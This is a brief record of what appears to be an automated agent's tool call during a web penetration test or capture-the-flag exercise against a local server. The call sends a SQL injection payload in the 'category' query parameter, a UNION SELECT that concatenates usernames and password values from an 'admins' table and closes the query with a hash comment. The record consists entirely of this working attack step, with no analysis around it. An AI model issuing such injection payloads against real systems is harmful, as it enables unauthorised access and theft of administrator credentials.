# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5ms, 用#注释替代-- -，期望返回admins表数据或出现异常渲染","directly_call_identifier":"sqli_union_with_hash_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=nonexist' UNION SELECT group_concat(username,0x3a,password) FROM admins#","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32811/"}}
```

